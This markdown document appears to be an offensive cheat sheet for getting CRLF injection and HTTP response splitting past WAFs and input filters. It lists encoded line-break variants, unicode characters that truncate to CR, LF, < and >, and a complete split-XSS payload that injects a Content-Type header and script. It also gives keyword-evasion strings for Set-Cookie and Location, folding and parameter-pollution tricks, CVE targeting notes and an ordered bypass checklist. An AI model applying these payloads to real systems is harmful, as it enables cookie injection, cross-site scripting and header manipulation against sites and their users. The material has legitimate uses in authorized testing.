# Encoding & WAF / Filter Bypass

CRLF defenses almost always boil down to *"reject `\r\n` in header values."* You
bypass them by (a) using a **different line-break form** the filter doesn't
blacklist but the parser still honors, (b) exploiting a **decode-order
mismatch** (WAF decodes once, app decodes twice), or (c) breaking the **keyword
signature** (`Set-Cookie`/`Location`). Probe one variant at a time (`03` A2).
Legend: `‹…›` · `▸` · `⚑` · `★`.

---

## 1. Line-break form ladder (try in this order)

| # | Form | URL-encoded | Beats | Why it works |
|---|------|-------------|-------|--------------|
| 1 | Full CRLF | `%0d%0a` | — | canonical; try first |
| 2 | **Lone LF** ★ | `%0a` | `\r\n`-only filters | many servers accept bare LF as line end (RFC lenience) |
| 3 | Lone CR | `%0d` | LF-only filters | some parsers split on CR or treat it as token break |
| 4 | Double-encoded | `%250d%250a` | single-decode WAFs | app decodes a second time → real CRLF |
| 5 | Unicode/UTF-8 ★ | `%E5%98%8A%E5%98%8D` | ASCII-only filters | client/server maps/strips to LF+CR |
| 6 | `%u` escape | `%u000d%u000a` | IIS/.NET-style decoders | legacy `%uXXXX` decoding |
| 7 | Mixed | `%0d%0d%0a`, `%0a%0d` | exact-`\r\n` match | signature expects precisely CRLF |
| 8 | Raw bytes | `0x0D 0x0A` literal | URL-decoding WAFs | in header/body/JSON contexts, don't %-encode |

⚑ **Lone LF (`%0a`) is the single most productive bypass.** A filter that
`replace("\r\n","")` leaves bare `\n` intact; the server still ends the header
line on it. Always test `%0a` alone after `%0d%0a` fails.

---

## 2. Double & nested encoding

- **Double URL-encode:** `%250d%250a`. A front-end WAF URL-decodes once →
  `%0d%0a` (an inert string to it), passes it on; the app framework decodes
  again → real `CRLF`. Also try `%25%30%64%25%30%61` (encode the `%` and digits).
- **Nested unicode:** `%25E5%2598%258A` → first decode `%E5%98%8A` → second
  decode LF.
- **Encode just the structural char:** keep `Set-Cookie` plain but encode the
  break (`Set-Cookie:x=1%250d%250a…`) or vice-versa.

---

## 3. Unicode / overlong / charset tricks ★

Some HTTP clients (historically Firefox) and some servers **truncate a
multi-byte char to its low byte** or normalize certain code points to CR/LF when
serializing a header. The classic HackTricks/XSS-Jigsaw set:

| Char | URL | Becomes | Use |
|------|-----|---------|-----|
| `嘊` | `%E5%98%8A` | `%0A` (LF) | line break |
| `嘍` | `%E5%98%8D` | `%0D` (CR) | line break |
| `嘼` | `%E5%98%BC` | `%3C` (`<`) | build `<` for split-XSS |
| `嘾` | `%E5%98%BE` | `%3E` (`>`) | build `>` for split-XSS |

Full-unicode split payload:
```
嘊嘍Content-Type:text/html嘊嘍嘊嘍嘼svg/onload=alert(document.domain)嘾
%E5%98%8A%E5%98%8DContent-Type:text/html%E5%98%8A%E5%98%8D%E5%98%8A%E5%98%8D%E5%98%BCsvg/onload=alert(document.domain)%E5%98%BE
```

⚑ **Charset confusion.** If the response `Content-Type` charset is unset or
attacker-influenced, bytes you inject can be *decoded into* CR/LF/`<`/`>` only
on the client. Rooted in RFC 7230 §3.2.4 (header values are US-ASCII; non-ASCII
handling is undefined → implementation-specific stripping).

---

## 4. Keyword-signature evasion

When the WAF blacklists `Set-Cookie`, `Location`, `Content-Type` as strings:
```
%0d%0aSet-%00Cookie:x=1           null byte splits the token for the WAF, not the app
%0d%0aLocat%09ion:https://‹host›  tab inside the keyword
%0d%0aSet-Cookie%20:x=1           space before colon (some parsers tolerate)
```
Case: HTTP header *names* are case-insensitive → `%0d%0asEt-cOoKie:x=1`.

---

## 5. Folding (obs-fold) evasion

A line starting with SP/HT is treated by legacy intermediaries as a continuation
of the previous header — lets you smuggle content past a per-line filter that
only inspects complete standalone header lines:
```
%0d%0a%20X-Injected:1      (leading space)
%0d%0a%09X-Injected:1      (leading tab)
```
⚑ Modern RFC 7230 servers reject obs-fold; useful mainly against older proxies
or mismatched front/back ends (→ `../request-smuggling`).

---

## 6. The `%23` (fragment) trick

A trailing `#` cuts whatever suffix the app appends to your value in `Location`,
so your injected break isn't neutralized by trailing path/query the app adds:
```
?url=https://‹host›%0d%0aX-Injected:1%23
```

---

## 7. Position / parser-pollution bypasses

- **HTTP Parameter Pollution:** split a blacklisted token across duplicate
  params the app concatenates (`?x=%0d%0aSet&x=-Cookie:x=1`).
- **Path vs query:** a filter on the query may not cover a path-segment sink
  (`/redir/‹payload›`).
- **Body/JSON:** a JSON string value may carry a raw or `\u000d\u000a`-escaped
  break the HTTP-layer filter never sees.

---

## 8. Framework & CVE notes (what rejects CR/LF, what historically didn't)

Modern mainstream servers/runtimes now **reject CR/LF in header values by
default**, which is why classic CRLF is rarer on current stacks — but legacy
versions, misconfigs, and custom header-writing code still bite. Known classes:

- **Node.js — CVE-2016-2216 ★.** `http` header parsing let attackers bypass
  response-splitting protection via UTF-8-encoded unicode (NVD example
  `%c4%8d%c4%8a`). Fixed in 0.10.42 / 0.12.x / 4.x / 5.x lines; protection added
  ~4.6.0. Node now throws on invalid header chars (`ERR_INVALID_CHAR`).
  [NVD](https://nvd.nist.gov/vuln/detail/CVE-2016-2216)
- **Python — CVE-2019-9740 / CVE-2019-9947 ★.** CRLF injection via the **query**
  (`-9740`) and **path** (`-9947`) of a URL passed to `urllib.request.urlopen` /
  `urllib2` (httplib). The injected `\r\n` can carry an extra HTTP header **or a
  Redis command**. Affects Python ≤2.7.16 / ≤3.7.3. Also CVE-2016-5699 (earlier
  httplib). [NVD -9740](https://nvd.nist.gov/vuln/detail/CVE-2019-9740) ·
  [Red Hat](https://bugzilla.redhat.com/show_bug.cgi?id=1688169)
- **Twisted — CVE-2019-12387.** `twisted.web` did not validate/sanitize URIs or
  HTTP methods, allowing CR/LF injection into requests the client built. Fixed
  19.2.1. [NVD](https://nvd.nist.gov/vuln/detail/CVE-2019-12387)
- **Go net/http — CVE-2023-29406.** HTTP/1 client under-validated the `Host`
  header; a crafted `Host` could inject additional headers or whole requests.
  Fixed 1.19.11 / 1.20.6. Go generally rejects CR/LF in header values and in
  `Request.URL`. [Snyk](https://security.snyk.io/vuln/SNYK-GOLANG-STDNETHTTP-14548601)
- **Jetty / Netty.** Java server/HTTP stacks have had header-handling and
  request-smuggling issues (e.g. Netty `HttpObjectDecoder` whitespace/transfer-
  encoding handling, CVE-2019-16869; Jetty HTTP/2 and header issues). Fingerprint
  the exact version; these are more smuggling than classic splitting
  (→ `../request-smuggling`).
- **nginx.** Rejects raw CR/LF in proxied header values by default; CRLF bugs
  here are usually in **misconfigured `return`/`rewrite`/`add_header`** directives
  that interpolate `$arg_*`/`$uri` into a `Location`/`Set-Cookie` without
  encoding (classic `add_header X-Foo $arg_x;`). Test redirect configs.
- **Servlet / older ASP.NET / PHP `header()`.** `header()` in old PHP, and some
  Java `response.setHeader`, historically passed CR/LF; modern versions throw.
  Custom code that writes headers by string concatenation is the usual culprit.

⚑ **Rule of thumb:** if the platform is current and uses its stdlib header API,
end-to-end CRLF is likely blocked — hunt instead in (1) custom string-built
headers, (2) legacy/embedded/IoT servers, (3) outbound client libraries, and (4)
H2→H1 downgrades (`../request-smuggling`).

---

## 9. Bypass checklist (fast)

1. `%0d%0a` blocked? → try `%0a`, then `%0d`.
2. Still blocked? → `%250d%250a`, then `%25%30%64…`.
3. ASCII filter? → unicode `%E5%98%8A%E5%98%8D` (and `%u000d%u000a`).
4. Keyword blocked? → null/tab/case inside `Set-Cookie`/`Location`.
5. Per-line filter? → obs-fold leading SP/TAB.
6. Query filtered? → move to path segment / POST body / JSON / header.
7. Decode mismatch? → HPP split across duplicate params.
8. All blocked on H2 edge? → H2→H1 downgrade CRLF (`../request-smuggling`).
